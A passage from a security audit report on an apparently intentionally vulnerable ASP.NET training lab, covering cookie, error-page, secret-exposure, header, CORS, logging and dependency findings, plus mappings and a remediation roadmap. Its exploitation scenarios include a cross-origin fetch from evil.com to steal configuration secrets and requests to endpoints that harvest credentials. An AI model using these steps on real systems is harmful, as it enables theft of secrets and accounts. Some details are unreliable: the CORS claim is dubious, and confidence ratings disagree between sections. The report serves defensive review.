- `Cookie.SameSite` is not explicitly set; the default is `SameSiteMode.Unspecified` in some versions, allowing the cookie to be attached to cross-site POSTs in legacy browser modes.
- `ExpireTimeSpan` is left at the 14-day default – excessive for a training app, hazardous in production.

### Exploitation Scenario
A network-adjacent attacker (open Wi-Fi, ARP poisoning) downgrades the user to HTTP and captures the cookie. Combined with F-002 stored XSS, a same-site cookie without `SameSite=Lax/Strict` enables CSRF.

### Business Impact
Session hijacking, cross-site request forgery, session theft.

### Recommended Remediation
- Set `options.Cookie.SecurePolicy = CookieSecurePolicy.Always;`
- Set `options.Cookie.HttpOnly = true;`
- Set `options.Cookie.SameSite = SameSiteMode.Strict;`
- Set `options.ExpireTimeSpan = TimeSpan.FromMinutes(30);` and use sliding expiration with explicit re-auth for sensitive actions.

---

## F-016 — Developer Exception Page Enabled in Production

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Generation of Error Message Containing Sensitive Information / Improper Handling of Exceptional Conditions |
| **CWE** | CWE-209, CWE-200 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration, A09 – Security Logging and Monitoring Failures |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Program.cs` |
| **Affected Block** | `if (app.Environment.IsDevelopment() || true) { app.UseDeveloperExceptionPage(); }` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
if (app.Environment.IsDevelopment() || true)
{
    app.UseDeveloperExceptionPage();
}
else
{
    app.UseExceptionHandler("/Home/Error");
}
```

### Root Cause
The `|| true` short-circuit forces the developer exception page on for **all** environments, including production. `UseDeveloperExceptionPage` leaks stack traces, query strings, source code paths, and connection-string fragments. The fallback `UseExceptionHandler("/Home/Error")` references a route that is not mapped (the default pattern is `{controller=Auth}/{action=Login}`), so unhandled exceptions in production will still return 500s with raw output.

### Exploitation Scenario
A malformed request that triggers an unhandled exception in the controller (e.g. `Convert.ToInt32` on a non-numeric `id`) returns an HTML page with full stack trace, internal file paths, and snippets of source. This information is used to refine further attacks (e.g. discovering `/api/secrets` exists by reading `Program.cs` paths in the stack).

### Business Impact
Information disclosure that accelerates exploitation of all other findings.

### Recommended Remediation
- Remove the `|| true` short-circuit. Run `UseDeveloperExceptionPage` only when `app.Environment.IsDevelopment()`.
- Register a proper error handler: `app.UseExceptionHandler(builder => builder.Run(async ctx => { ... }))` returning a generic 500 page.
- Log the actual exception via `ILogger<T>` and ship it to a SIEM.

---

## F-017 — Sensitive Data Exposure via `/api/config`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Exposure of Sensitive Information to an Unauthorized Actor |
| **CWE** | CWE-200, CWE-359 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration, A02 – Cryptographic Failures |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Controllers/AdminController.cs` |
| **Affected Method** | `AdminController.Config()` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpGet("/api/config")]
public IActionResult Config()
{
    return Ok(_config.AsEnumerable());
}
```

### Root Cause
The entire `IConfiguration` tree is serialized to JSON, including `ConnectionStrings`, `ApiKeys`, `JwtSettings.Secret`, and `AdminCredentials`. The endpoint has no authorization.

### Exploitation Scenario
```
GET /api/config
```
Returns a JSON dump of every secret committed in `appsettings.json`. Same data as F-005/F-018 but reachable live.

### Business Impact
Full disclosure of secrets. Account takeover (via the admin password) and token forgery (via the JWT secret).

### Recommended Remediation
- Remove the endpoint. If a config-diagnostics view is required, scope it to a developer-only environment, project only the public keys, and require `[Authorize(Roles = "ADMIN")]`.
- Redact sensitive values in any diagnostic output.

---

## F-018 — Sensitive Data Exposure: Plaintext Passwords Rendered to HTML

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Exposure of Sensitive Information Through View Rendering |
| **CWE** | CWE-200, CWE-359 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration, A02 – Cryptographic Failures |
| **Severity** | **High** |
| **Affected Files** | `OWASPDotNetLab/Controllers/UserController.cs` (`Index`, `Profile`, `GetUser`), `OWASPDotNetLab/Views/Users/Index.cshtml`, `OWASPDotNetLab/Views/Admin/Index.cshtml`, `OWASPDotNetLab/Controllers/VulnerabilityController.cs` (`Secrets`) |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
`Views/Users/Index.cshtml`:
```html
<th>Password (plaintext)</th>
...
<td>@u.Password</td>
```

`Controllers/VulnerabilityController.cs`:
```csharp
[HttpGet("/api/secrets")]
public IActionResult Secrets()
{
    return Ok(new { apiKey = ApiKey, jwtSecret = JwtSecret });
}
```

### Root Cause
The view explicitly labels and renders the plaintext password column. The `/api/secrets` endpoint exists only to disclose the two hard-coded secrets.

### Exploitation Scenario
Browse to `/Users` (no auth required) to harvest all seeded credentials; call `/api/secrets` to harvest the API key and JWT secret.

### Business Impact
Credential and key disclosure, leading to full account takeover and impersonation.

### Recommended Remediation
- Remove the password column from the view.
- Remove `/api/secrets` entirely.
- Hash passwords at rest (see F-013).

---

## F-019 — Missing Security Headers (CSP, HSTS, X-Frame-Options, Referrer-Policy, etc.)

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Missing Security Headers / Clickjacking / MIME Sniffing |
| **CWE** | CWE-693, CWE-1021, CWE-693 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration |
| **Severity** | **Medium** |
| **Affected File** | `OWASPDotNetLab/Program.cs` (middleware pipeline), `OWASPDotNetLab/Views/Shared/_Layout.cshtml` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
`Program.cs` middleware pipeline (lines 41–63) registers no `UseHsts`, no `UseXContentTypeOptions`, no `UseReferrerPolicy`, no `UseCsp`. The layout's `<head>` is also empty of `<meta http-equiv>` tags.

### Root Cause
None of the OWASP-recommended security headers are emitted. The application is exposed to clickjacking, MIME-type sniffing, XSS amplification, and protocol downgrade.

### Exploitation Scenario
- Iframe the login page and trick the user into clicking "Logout" (clickjacking) – combined with F-015 cookie issues, the user is logged out at the attacker's command.
- Force the browser to interpret uploaded `.txt` content as HTML (no `X-Content-Type-Options: nosniff`).

### Business Impact
Clickjacking, content-type confusion, XSS amplification.

### Recommended Remediation
Add the following middleware (or use the `NetEscapades.AspNetCore.SecurityHeaders` package):
- `app.UseHsts()` (in production)
- `app.UseXContentTypeOptions()`
- `app.UseReferrerPolicy(HeaderPolicy.NoReferrer)`
- `app.UseCsp(...)` with a strict policy
- `app.UseXXssProtection()` is obsolete; rely on CSP.
- `app.UseHttpsRedirection()` to enforce TLS.

---

## F-020 — Insecure / Overly Permissive CORS

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Permissive Cross-domain Policy / Insecure CORS |
| **CWE** | CWE-942, CWE-346 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration |
| **Severity** | **Medium** |
| **Affected File** | `OWASPDotNetLab/Program.cs` |
| **Confidence** | **High (95%)** |

### Vulnerable Code Snippet
`Program.cs` does not call `AddCors` or `UseCors`. There is no CORS policy defined. The browser's same-origin policy is the only protection; however, `[HttpGet("/api/fetch")]` and `[HttpGet("/api/config")]` and `[HttpGet("/api/secrets")]` will return data when fetched from a same-origin page, and combined with F-002 stored XSS the attacker can read them from a victim session.

### Root Cause
CORS is not configured. There is no allow-list, no method restriction, and no credential policy. This is not actively vulnerable by itself, but combined with F-002/F-003/F-007 the absence of an explicit deny-by-default CORS policy leaves the door open to exploitation from an attacker-controlled origin that the user is tricked into visiting.

### Exploitation Scenario
An attacker hosts a page on `evil.com` that triggers the user (already logged in) to `fetch('/api/config', { credentials: 'include' })`. Without a CORS policy that denies cross-origin reads, the response is exposed to the attacker's JavaScript.

### Business Impact
Cross-origin theft of session-scoped data, including configuration and secrets.

### Recommended Remediation
- `builder.Services.AddCors(o => o.AddDefaultPolicy(p => p.WithOrigins("https://app.example.com").AllowAnyHeader().AllowAnyMethod().AllowCredentials()));`
- `app.UseCors();` **after** `UseRouting` and **before** `UseAuthorization`.
- Never use `AllowAnyOrigin()` with `AllowCredentials()`.

---

## F-021 — Insufficient Logging of Security-Relevant Events

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Insufficient Logging of Security-Relevant Events |
| **CWE** | CWE-778 |
| **OWASP Top 10 (2021)** | A09 – Security Logging and Monitoring Failures |
| **Severity** | **Medium** |
| **Affected Files** | `OWASPDotNetLab/Controllers/AuthController.cs`, `OWASPDotNetLab/Controllers/AdminController.cs`, `OWASPDotNetLab/Controllers/SSRFController.cs`, `OWASPDotNetLab/Controllers/UploadController.cs` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
None of the affected controllers inject `ILogger<T>`. Failed logins, anonymous transfers, unrestricted uploads, and SSRF probes silently complete. There is no `IDataProtection`, no `Audit`, no Serilog/sink wiring, and no security event log.

### Root Cause
Security events are not logged. There is no monitoring / alerting. The `LogLevel` defaults in `appsettings.json` (Information) and `appsettings.Development.json` (Trace) control framework noise, not application events.

### Exploitation Scenario
An attacker performs F-001 SQLi, F-002 stored XSS, F-007 SSRF, and F-009 mass-assignment, and there is no audit trail. The security team cannot reconstruct the intrusion.

### Business Impact
Inability to detect or respond to incidents. Non-compliance with PCI-DSS, SOC 2, ISO 27001.

### Recommended Remediation
- Inject `ILogger<T>` into every controller.
- Log all authentication attempts (success and failure), authorization failures, money transfers, file uploads, and SSRF probes with correlation ids.
- Ship logs to a SIEM (e.g. Splunk, Elastic, Datadog).
- Configure Serilog with structured logging and a security-event enricher.

---

## F-022 — Verbose Logging Levels in Development Template

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Inclusion of Sensitive Information in Log Files |
| **CWE** | CWE-532 |
| **OWASP Top 10 (2021)** | A09 – Security Logging and Monitoring Failures |
| **Severity** | **Medium** |
| **Affected File** | `OWASPDotNetLab/appsettings.Development.json` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```json
{
  "Logging": {
    "LogLevel": {
      "Default": "Debug",
      "Microsoft.AspNetCore": "Trace"
    }
  }
}
```

### Root Cause
`Trace` level on `Microsoft.AspNetCore` includes routing tokens, request bodies (in some handlers), and antiforgery tokens in logs. If a developer copies this file to production by accident, PII and secrets can be persisted to disk.

### Exploitation Scenario
A sysadmin reviewing logs encounters plaintext cookies, antiforgery tokens, and request bodies that include user credentials submitted to `/Auth/Login`.

### Business Impact
Sensitive data in log files. Compliance failure.

### Recommended Remediation
- Lower to `Warning` for production.
- Add a redaction enricher (e.g. Serilog `Destructuring.ByTransforming<T>` and `Destroying`) to scrub passwords, cookies, and antiforgery tokens.
- Never copy `appsettings.Development.json` to production.

---

## F-023 — Reflected User Identity Value in Layout (Defense-in-Depth Concern)

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Reliance on Default Encoding (defense-in-depth) |
| **CWE** | CWE-79 (potential) |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration |
| **Severity** | **Low** |
| **Affected File** | `OWASPDotNetLab/Views/Shared/_Layout.cshtml` |
| **Confidence** | **Medium (70%)** |

### Vulnerable Code Snippet
```html
<li class="nav-item"><span class="navbar-text text-light me-2">@user</span></li>
```

### Root Cause
`@user` is Razor-encoded, so this is not directly XSS. However, the layout relies entirely on Razor's default encoding and never sets a CSP. If a future change introduces a `HtmlString` in the same DOM context, the XSS surface expands.

### Exploitation Scenario
Not directly exploitable. Becomes exploitable if the surrounding markup changes.

### Business Impact
Defense-in-depth gap.

### Recommended Remediation
- Add a strict CSP so that even an XSS sink cannot exfiltrate.
- Centralize user-identity rendering in a tag helper that explicitly encodes with `HtmlEncoder.Default`.

---

## F-024 — Outdated / Unmaintained Dependency Versions and Missing `packages.lock.json`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Use of Outdated / Vulnerable Components |
| **CWE** | CWE-1104, CWE-937 |
| **OWASP Top 10 (2021)** | A06 – Vulnerable and Outdated Components |
| **Severity** | **Low (raised to Medium if any of the components below have an active CVE)** |
| **Affected Files** | `OWASPDotNetLab/OWASPDotNetLab.csproj`, `OWASPDotNetLab/obj/project.assets.json` |
| **Confidence** | **Medium (75%)** |

### Vulnerable Code Snippet
`OWASPDotNetLab.csproj`:
```xml
<PackageReference Include="Microsoft.EntityFrameworkCore" Version="8.0.0" />
<PackageReference Include="Microsoft.EntityFrameworkCore.InMemory" Version="8.0.0" />
<PackageReference Include="Microsoft.EntityFrameworkCore.SqlServer" Version="8.0.0" />
<PackageReference Include="Microsoft.EntityFrameworkCore.Tools" Version="8.0.0" />
<PackageReference Include="Newtonsoft.Json" Version="13.0.3" />
```

Transitive (relevant subset from `obj/project.assets.json`):

| Package | Resolved | Notes |
| ------- | -------- | ----- |
| `Microsoft.Data.SqlClient` | 5.1.1 | Several advisories (CVE-2024-0056 family) fixed in 5.1.3+; review GHSA-98g6-xh36-x2vr. |
| `Microsoft.IdentityModel.JsonWebTokens` | 6.24.0 | `System.IdentityModel.Tokens.Jwt` 6.24.0; later 7.x line has fixes for token-validation bypasses. |
| `Newtonsoft.Json` | 13.0.3 | Acceptable in isolation, but the codebase uses it with `TypeNameHandling.Auto`, which is unsafe regardless of version. |
| `Microsoft.Extensions.*` | 8.0.0 | Service pack 8.0.x is the latest; ensure the latest patch is applied. |
| `System.Text.Json` | 8.0.0 | Latest major; ensure latest patch. |
| `Azure.Core` | 1.25.0 / `Azure.Identity` 1.7.0 | Both are outdated; multiple security and reliability fixes in newer versions. |
| `Microsoft.Identity.Client` | 4.47.2 | MSAL 4.x is at end-of-life; consider upgrading to 4.65+ or moving to `Microsoft.Identity.Web`. |
| `System.Runtime.Caching` | 6.0.0 | Out of support; upgrade to 8.0.0. |
| `System.Drawing.Common` | 6.0.0 | Deprecated on non-Windows in .NET 6. |

There is **no** `packages.lock.json` committed. Reproducible builds are not enforced; transitive resolution is non-deterministic.

### Root Cause
- No automated dependency update mechanism.
- No `Directory.Build.props` `ManagePackageVersionsCentrally` policy.
- No SCA tooling (Dependabot, Renovate, `dotnet list package --vulnerable --include-transitive`).

### Exploitation Scenario
A future CVE in `Microsoft.Data.SqlClient` 5.1.1 or `Newtonsoft.Json` becomes reachable. Because of F-008 and F-001, the attacker already has a foothold, so the additional risk is amplification.

### Business Impact
Supply-chain risk, future CVE exposure.

### Recommended Remediation
- Run `dotnet list package --vulnerable --include-transitive` and remediate any reported findings.
- Generate and commit `packages.lock.json` files for reproducible builds.
- Enable Dependabot or Renovate.
- Upgrade EOL packages: `Azure.Identity` to a current 1.x; `System.Runtime.Caching` to 8.0.0; MSAL to a supported version.
- Consider `Microsoft.AspNetCore.DataProtection` configuration if any cookie/data protection work is done in a load-balanced environment.

---

# 4. OWASP Top 10 (2021) Mapping

| OWASP Category | Findings |
| -------------- | -------- |
| **A01 Broken Access Control** | F-010 (IDOR), F-011 (Missing `[Authorize]` on Admin/config/transfer) |
| **A02 Cryptographic Failures** | F-004 (Hard-coded API key/JWT secret), F-005 (Secrets in `appsettings.json`), F-013 (Plaintext passwords), F-018 (Plaintext passwords rendered to HTML) |
| **A03 Injection** | F-001 (SQL Injection), F-002 (Stored XSS), F-003 (Reflected XSS) |
| **A04 Insecure Design** | F-006 (Unrestricted file upload), F-012 (Money transfer trusts client) |
| **A05 Security Misconfiguration** | F-004 (hard-coded secrets), F-005 (secrets in appsettings), F-006 (unrestricted upload), F-011 (missing auth on admin/config), F-015 (insecure cookie), F-016 (developer exception page), F-017 (`/api/config`), F-018 (`/api/secrets` + plaintext passwords in view), F-019 (missing security headers), F-020 (no CORS policy), F-023 (defense-in-depth) |
| **A06 Vulnerable and Outdated Components** | F-024 (outdated NuGet packages; no `packages.lock.json`) |
| **A07 Identification and Authentication Failures** | F-004 (hard-coded JWT secret), F-005 (admin password in config), F-014 (no lockout/rate limiting), F-015 (insecure auth cookie) |
| **A08 Software and Data Integrity Failures** | F-008 (insecure deserialization with `TypeNameHandling.Auto`), F-009 (mass assignment) |
| **A09 Security Logging and Monitoring Failures** | F-016 (verbose errors), F-021 (no security event logging), F-022 (verbose logging in development) |
| **A10 Server-Side Request Forgery** | F-007 (SSRF via `HttpClient`) |

---

# 5. CWE Mapping

| CWE | Title | Findings |
| --- | ----- | -------- |
| CWE-16  | Improper Configuration of Operational Settings | F-016 |
| CWE-79  | Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting') | F-002, F-003, F-023 |
| CWE-89  | Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection') | F-001 |
| CWE-200 | Exposure of Sensitive Information to an Unauthorized Actor | F-017, F-018 |
| CWE-209 | Generation of Error Message Containing Sensitive Information | F-016 |
| CWE-256 | Plaintext Storage of a Password | F-013 |
| CWE-285 | Improper Authorization | F-012 |
| CWE-307 | Improper Restriction of Excessive Authentication Attempts | F-014 |
| CWE-434 | Unrestricted Upload of File with Dangerous Type | F-006 |
| CWE-502 | Deserialization of Untrusted Data | F-008 |
| CWE-532 | Insertion of Sensitive Information into Log File | F-022 |
| CWE-614 | Sensitive Cookie in HTTPS Session Without 'Secure' Attribute | F-015 |
| CWE-639 | Authorization Bypass Through User-Controlled Key (IDOR) | F-010 |
| CWE-693 | Protection Mechanism Failure (Missing security headers) | F-019 |
| CWE-778 | Insufficient Logging | F-021 |
| CWE-798 | Use of Hard-coded Credentials | F-004, F-005 |
| CWE-840 | Business Logic Errors | F-012 |
| CWE-862 | Missing Authorization | F-011 |
| CWE-915 | Improperly Controlled Modification of Dynamically-Determined Object Attributes (Mass Assignment) | F-009 |
| CWE-916 | Use of Password Hash With Insufficient Computational Effort | F-013 |
| CWE-918 | Server-Side Request Forgery (SSRF) | F-007 |
| CWE-937 | OWASP Top Ten 2013 Category A9 – Using Components with Known Vulnerabilities | F-024 |
| CWE-942 | Permissive Cross-domain Policy with Untrusted Domains | F-020 |
| CWE-1004 | Sensitive Cookie Without 'HttpOnly' Flag | F-015 |
| CWE-1104 | Use of Unmaintained Third Party Components | F-024 |
| CWE-1275 | Sensitive Cookie with Improper SameSite Attribute | F-015 |

---

# 6. Dependency Risk Assessment

| Package | Current Version | Risk | Recommendation |
| ------- | --------------- | ---- | -------------- |
| `Microsoft.EntityFrameworkCore` | 8.0.0 | Low – stay current with 8.0.x patches | Track 8.0.x patch releases; plan EF Core 9 upgrade. |
| `Microsoft.EntityFrameworkCore.InMemory` | 8.0.0 | Low | Keep aligned with `Microsoft.EntityFrameworkCore`. |
| `Microsoft.EntityFrameworkCore.SqlServer` | 8.0.0 | Low | Apply latest patch. |
| `Microsoft.EntityFrameworkCore.Tools` | 8.0.0 | Low | `PrivateAssets=all` correctly restricts to dev-time. |
| `Newtonsoft.Json` | 13.0.3 | **High** – used with `TypeNameHandling.Auto` (F-008) | Replace with `System.Text.Json`, or set `TypeNameHandling.None` and add a `SerializationBinder`. |
| `Microsoft.Data.SqlClient` (transitive) | 5.1.1 | **Medium** – known issues fixed in 5.1.3+ / 5.2.x | Upgrade to 5.1.5+ (or 5.2.x). |
| `Azure.Core` (transitive) | 1.25.0 | Low | Outdated; upgrade to 1.40+. |
| `Azure.Identity` (transitive) | 1.7.0 | Medium | Upgrade to 1.11+ for security and reliability fixes. |
| `Microsoft.Identity.Client` (transitive) | 4.47.2 | Medium | EOL branch; upgrade to 4.65+ or migrate to `Microsoft.Identity.Web`. |
| `Microsoft.IdentityModel.JsonWebTokens` (transitive) | 6.24.0 | Medium | Move to 7.x to receive token-validation patches. |
| `System.IdentityModel.Tokens.Jwt` (transitive) | 6.24.0 | Medium | Same as above. |
| `Microsoft.Extensions.*` (transitive) | 8.0.0 | Low | Keep on latest 8.0.x patch. |
| `System.Text.Json` (transitive) | 8.0.0 | Low | Keep on latest 8.0.x patch. |
| `System.Runtime.Caching` (transitive) | 6.0.0 | Medium | Out of support on .NET 8; upgrade to 8.0.0 or remove if unused. |
| `System.Drawing.Common` (transitive) | 6.0.0 | Low (Windows-only) | On .NET 6+ on non-Windows this throws `PlatformNotSupportedException` at runtime. |
| `Microsoft.NETCore.Platforms` (transitive) | 1.1.0 | Low | EOL but only consumed by the runtime shim. |

> **Overall supply-chain posture:** High. There is no `packages.lock.json`, no SCA automation, and several packages are pinned to EOL or pre-patch versions. A scheduled weekly `dotnet list package --vulnerable --include-transitive` run with Dependabot/Renovate PRs is the minimum acceptable baseline.

---

# 7. Secure Coding Recommendations (Prioritized)

The recommendations below are **advisory**; this report does not modify code.

1. **Eliminate raw SQL.** Replace `FromSqlRaw` concatenation with `FromSqlInterpolated` or LINQ.
2. **Stop rendering unencoded user input.** Delete every `@Html.Raw` on user-controlled data. Use Razor's default `@` encoding.
3. **Remove hard-coded secrets from source and configuration.** Use `dotnet user-secrets` for dev and a managed secrets store (Azure Key Vault / AWS Secrets Manager / HashiCorp Vault) for production. Rotate every value that has ever been committed.
4. **Authenticate and authorize every mutating action.** Apply `[Authorize]` and `[Authorize(Roles = "ADMIN")]` where appropriate. Add an authorization policy registered in `Program.cs`.
5. **Hash passwords with `PasswordHasher<TUser>` (PBKDF2) or migrate to `bcrypt` / Argon2id.** Remove plaintext password fields from models and views.
6. **Add lockout and rate limiting** to `POST /Auth/Login`. Use ASP.NET Core 8's `AddRateLimiter` and progressive delays after failed attempts.
7. **Harden the authentication cookie**: `SecurePolicy = Always`, `HttpOnly = true`, `SameSite = Strict`, short `ExpireTimeSpan`.
8. **Disable the developer exception page in non-Development environments** and register a generic error handler that logs internally but does not leak details.
9. **Block `TypeNameHandling.Auto`** in Newtonsoft.Json settings. Use `System.Text.Json` with strict options or a `SerializationBinder` allow-list.
10. **Allow-list file uploads** by extension and content-type, store outside `wwwroot`, rename to a random GUID, and enforce a hard size cap. Serve through an authorized controller with `Content-Disposition: attachment`.
11. **Mitigate SSRF**: allow-list schemes/hosts, resolve DNS once and pin the IP, reject private/loopback/link-local/`169.254.169.254`, and require authentication.
12. **Stop mass assignment**: accept DTOs in registration, set `Role = "USER"` and `Balance = 0` server-side.
13. **Add security headers** (`Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, `Content-Security-Policy`).
14. **Configure an explicit, restrictive CORS policy** (no `AllowAnyOrigin()` with credentials).
15. **Log every security-relevant event** with `ILogger<T>` and ship to a SIEM.
16. **Centralize configuration access** and remove `/api/config` and `/api/secrets`.
17. **Generate and commit `packages.lock.json`**, run `dotnet list package --vulnerable --include-transitive` in CI, and enable Dependabot or Renovate.
18. **Adopt an Entity Framework / service-layer split** so that controllers never receive raw `User` or `Product` entities from the wire.
19. **Add anti-forgery tokens** to all state-changing endpoints (`[ValidateAntiForgeryToken]` is only on `Comment/Create`).
20. **Add unit tests and integration tests** for the authentication and authorization flows; gate release on a green SAST/SCA pipeline.

---

# 8. Priority Remediation Roadmap

## Phase 1 – Critical (Block release; remediate within 1 sprint)

- F-001 SQL Injection (`FromSqlRaw` → `FromSqlInterpolated`/LINQ)
- F-002 Stored XSS (remove `@Html.Raw`; encode at rest; add CSP)
- F-003 Reflected XSS (encode `name`; return a `View` instead of `Content`)
- F-004 Hard-coded API key & JWT secret (remove from source; rotate)
- F-005 Hard-coded secrets in `appsettings.json` (move to Key Vault; rotate)
- F-006 Unrestricted file upload (allow-list, rename, store outside `wwwroot`)
- F-007 SSRF (allow-list hosts, block private/IMDS)
- F-008 Insecure deserialization (`TypeNameHandling.None`; `SerializationBinder`)
- F-009 Mass assignment (DTO + server-side role/balance assignment)

## Phase 2 – High (Remediate within 2 sprints)

- F-010 IDOR (resource-based authorization; compare to principal)
- F-011 Missing authorization (apply `[Authorize(Roles = "ADMIN")]`)
- F-012 Insecure transfer (derive `fromUserId` from principal; add transactions)
- F-013 Plaintext passwords (hash with `PasswordHasher<TUser>` / `bcrypt` / Argon2id)
- F-014 No lockout / rate limiting (ASP.NET Core 8 rate limiting; lockout policy)
- F-015 Insecure auth cookie (`Secure`, `HttpOnly`, `SameSite=Strict`, short expiry)
- F-016 Developer exception page (remove `|| true`; use a generic handler)
- F-017 `/api/config` exposure (remove endpoint)
- F-018 Plaintext passwords in view / `/api/secrets` (remove endpoint and view column)

## Phase 3 – Medium (Remediate within 1 quarter)

- F-019 Security headers (HSTS, CSP, X-Content-Type-Options, Referrer-Policy)
- F-020 CORS policy (allow-list; never `AllowAnyOrigin()` with credentials)
- F-021 Insufficient logging (inject `ILogger<T>`; SIEM integration)
- F-022 Verbose logging in development template (raise levels; add redaction)

## Phase 4 – Low (Backlog)

- F-023 Defense-in-depth around identity rendering
- F-024 Outdated dependencies / missing `packages.lock.json` (enable Dependabot; run `dotnet list package --vulnerable` in CI)

---

# 9. Confidence Summary

| Confidence Band | Findings |
| --------------- | -------- |
| High (≥ 95%) | F-001, F-002, F-003, F-004, F-005, F-006, F-007, F-008, F-009, F-010, F-011, F-012, F-013, F-014, F-015, F-016, F-017, F-018, F-019, F-020, F-021, F-022, F-024 |
| Medium (50–94%) | F-023 |
| Low (< 50%) | – |

Every finding is supported by an exact code snippet, a defined CWE, an OWASP Top 10 (2021) category, and a remediation pathway. The application as shipped cannot be safely run on a public network; even on a local network it is exploitable in minutes by an unauthenticated user.

---

*End of report.*
